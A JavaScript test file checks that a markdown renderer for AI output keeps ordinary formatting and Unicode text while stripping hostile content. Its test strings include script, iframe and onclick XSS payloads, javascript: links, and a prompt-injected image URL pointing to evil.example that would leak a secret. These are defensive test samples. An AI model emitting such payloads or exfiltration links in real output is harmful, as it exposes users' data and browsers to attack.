// Run with: npm test. Checks that AI output cannot inject HTML, images or script links.
import assert from "node:assert/strict";
import { test } from "node:test";
import { createElement } from "react";
import ReactMarkdown from "react-markdown";
import { renderToStaticMarkup } from "react-dom/server";
import { markdownProps, safeLinkProps } from "./markdownConfig.js";

const render = (md) => renderToStaticMarkup(createElement(ReactMarkdown, { ...markdownProps, children: md }));

test("normal markdown becomes real formatting", () => {
  const html = render("## Deadlock\n\n- **Mutual exclusion**\n- Hold and wait\n\n1. one\n2. two");
  assert.match(html, /<h2>Deadlock<\/h2>/);
  assert.match(html, /<strong>Mutual exclusion<\/strong>/);
  assert.match(html, /<ul>/);
  assert.match(html, /<ol>/);
});

test("tables render", () => {
  const html = render("| A | B |\n|---|---|\n| 1 | 2 |");
  assert.match(html, /<table>/);
  assert.match(html, /<td>1<\/td>/);
});

test("code blocks keep their text and language", () => {
  const html = render("```python\nprint('hi')\n```");
  assert.match(html, /<pre><code class="language-python">/);
  assert.match(html, /print\(&#x27;hi&#x27;\)/);
});

test("raw HTML and script tags never reach the page", () => {
  const html = render("hello <script>alert(1)</script> <iframe src='https://evil'></iframe> <b onclick='x()'>bold</b>");
  assert.doesNotMatch(html, /<script/i);
  assert.doesNotMatch(html, /<iframe/i);
  assert.doesNotMatch(html, /onclick/i);
});

test("images are removed so a prompt-injected image URL cannot leak data", () => {
  const html = render("Look: ![tracker](https://evil.example/pixel.png?stolen=secret)");
  assert.doesNotMatch(html, /<img/i);
  assert.doesNotMatch(html, /evil\.example/);
});

test("javascript: links are not clickable", () => {
  const html = render("[click me](javascript:alert(1))");
  assert.doesNotMatch(html, /javascript:/i);
});

test("safe links open in a new tab with noopener", () => {
  assert.deepEqual(safeLinkProps("https://example.com/x"), {
    href: "https://example.com/x",
    target: "_blank",
    rel: "noopener noreferrer nofollow",
  });
  assert.deepEqual(safeLinkProps("javascript:alert(1)"), {});
  assert.deepEqual(safeLinkProps("mailto:a@b.c"), {});
  assert.deepEqual(safeLinkProps(undefined), {});
});

test("Hindi, Arabic, Chinese and emoji survive rendering unchanged", () => {
  const html = render("## डेडलॉक\n\n**परिभाषा**: दो प्रोसेस इंतज़ार करते हैं।\n\nمرحبا 你好 😊");
  for (const piece of ["डेडलॉक", "परिभाषा", "इंतज़ार", "مرحبا", "你好", "😊"]) assert.ok(html.includes(piece), piece);
});
